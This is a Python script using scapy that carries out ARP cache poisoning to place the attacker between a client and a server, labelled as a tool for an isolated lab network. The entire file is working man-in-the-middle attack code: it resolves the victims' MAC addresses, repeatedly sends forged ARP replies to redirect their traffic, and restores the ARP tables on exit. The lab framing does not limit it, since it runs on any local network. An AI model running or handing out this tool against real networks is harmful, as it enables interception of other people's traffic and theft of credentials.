#!/usr/bin/env python3
import argparse
import signal
import time

from scapy.all import ARP, Ether, conf, get_if_hwaddr, sendp, srp1


def parse_args():
    parser = argparse.ArgumentParser(description="ARP MITM for isolated lab network")
    parser.add_argument("--client", default="172.20.0.2")
    parser.add_argument("--server", default="172.20.0.3")
    parser.add_argument("--iface", default="eth0")
    parser.add_argument("--interval", type=float, default=1.0)
    return parser.parse_args()


def resolve_mac(address, iface):
    for _ in range(10):
        answer = srp1(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=address),
            iface=iface,
            timeout=1,
            verbose=False,
        )
        if answer is not None:
            return answer.hwsrc
        time.sleep(0.5)
    raise RuntimeError(f"cannot resolve MAC for {address}")


def send_arp(iface, ether_dst, ether_src, sender_ip, target_ip, target_mac):
    packet = Ether(src=ether_src, dst=ether_dst) / ARP(
        op=2,
        hwsrc=ether_src,
        psrc=sender_ip,
        hwdst=target_mac,
        pdst=target_ip,
    )
    sendp(packet, iface=iface, verbose=False)


def main():
    args = parse_args()
    conf.verb = 0
    attacker_mac = get_if_hwaddr(args.iface)
    client_mac = resolve_mac(args.client, args.iface)
    server_mac = resolve_mac(args.server, args.iface)

    print(
        f"ARP MITM iface={args.iface} attacker={attacker_mac} "
        f"client={args.client}/{client_mac} server={args.server}/{server_mac}",
        flush=True,
    )

    running = True

    def stop(_signum, _frame):
        nonlocal running
        running = False

    signal.signal(signal.SIGINT, stop)
    signal.signal(signal.SIGTERM, stop)

    try:
        while running:
            send_arp(args.iface, client_mac, attacker_mac, args.server, args.client, client_mac)
            send_arp(args.iface, server_mac, attacker_mac, args.client, args.server, server_mac)
            print("poison", flush=True)
            time.sleep(args.interval)
    finally:
        for _ in range(3):
            send_arp(args.iface, client_mac, server_mac, args.server, args.client, client_mac)
            send_arp(args.iface, server_mac, client_mac, args.client, args.server, server_mac)
            time.sleep(0.2)
        print("ARP restored", flush=True)


if __name__ == "__main__":
    main()
